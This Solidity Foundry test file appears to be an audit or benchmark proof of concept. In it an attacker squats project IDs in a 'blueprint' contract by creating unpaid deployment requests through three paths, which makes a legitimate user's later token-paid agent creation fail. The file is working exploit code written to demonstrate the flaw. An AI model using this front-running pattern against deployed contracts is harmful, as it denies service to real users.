// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";

contract Exploit_298_L11_r1 is ExhibitHarness {
    address internal legit;
    address internal attacker;
    uint256 internal constant ATTACKER_PK = 0xBAD;

    function _setupPayment() private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);
        blueprint.setUpdateCreateAgentTokenCost(address(mockToken), 10e18);
    }

    function _fundLegit() private {
        mockToken.mint(legit, 1000e18);
        vm.prank(legit);
        mockToken.approve(address(blueprint), type(uint256).max);
    }

    function _spam() private {
        bytes32 p1 = keccak256("spam-direct");
        vm.prank(attacker);
        blueprint.createProjectIDAndDeploymentRequest(p1, "spam1", "https://example.com");

        bytes32 p2 = keccak256("spam-sig");
        string memory prop2 = "spam2";
        string memory url2 = "https://example.com";
        bytes32 digest = blueprint.getRequestDeploymentDigest(p2, prop2, url2);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(ATTACKER_PK, digest);
        bytes memory sig = abi.encodePacked(r, s, v);
        vm.prank(attacker);
        blueprint.createProjectIDAndDeploymentRequestWithSig(p2, prop2, url2, sig);

        bytes32 p3 = keccak256("spam-private");
        vm.prank(attacker);
        blueprint.createProjectIDAndPrivateDeploymentRequest(p3, "spam3", workerAddress, "https://example.com");
    }

    function exploit() internal override {
        legit = vm.addr(0xB0B);
        attacker = vm.addr(ATTACKER_PK);

        _victim(legit);
        _attacker(attacker);
        _protocol(address(blueprint));
        _measureToken(address(mockToken));

        _impact("token_decimals", 18);
        _impact("cond_front_run", 1);

        _setupPayment();
        _fundLegit();

        bytes32 projectBefore = keccak256("legit-before");
        bytes memory dataBefore = abi.encodeWithSignature(
            "createAgentWithToken(bytes32,string,address,string,address)",
            projectBefore,
            "proposal-before",
            address(0),
            "https://example.com",
            address(mockToken)
        );
        vm.prank(legit);
        bool okBefore = _probe("legitCreateAgentWithToken", address(blueprint), dataBefore);
        assertTrue(okBefore, "legit before failed");

        _spam();

        bytes32 projectAfter = keccak256("legit-after");
        vm.prank(attacker);
        blueprint.createProjectIDAndDeploymentRequest(projectAfter, "spam-after", "https://example.com");

        assertEq(mockToken.balanceOf(attacker), 0, "attacker paid");
        assertTrue(blueprint.getLatestDeploymentRequestID(attacker) != bytes32(0), "no request created");

        bytes memory dataAfter = abi.encodeWithSignature(
            "createAgentWithToken(bytes32,string,address,string,address)",
            projectAfter,
            "proposal-after",
            address(0),
            "https://example.com",
            address(mockToken)
        );
        vm.prank(legit);
        bool okAfter = _probe("legitCreateAgentWithToken", address(blueprint), dataAfter);
        assertFalse(okAfter, "legit after succeeded despite squat");
    }
}
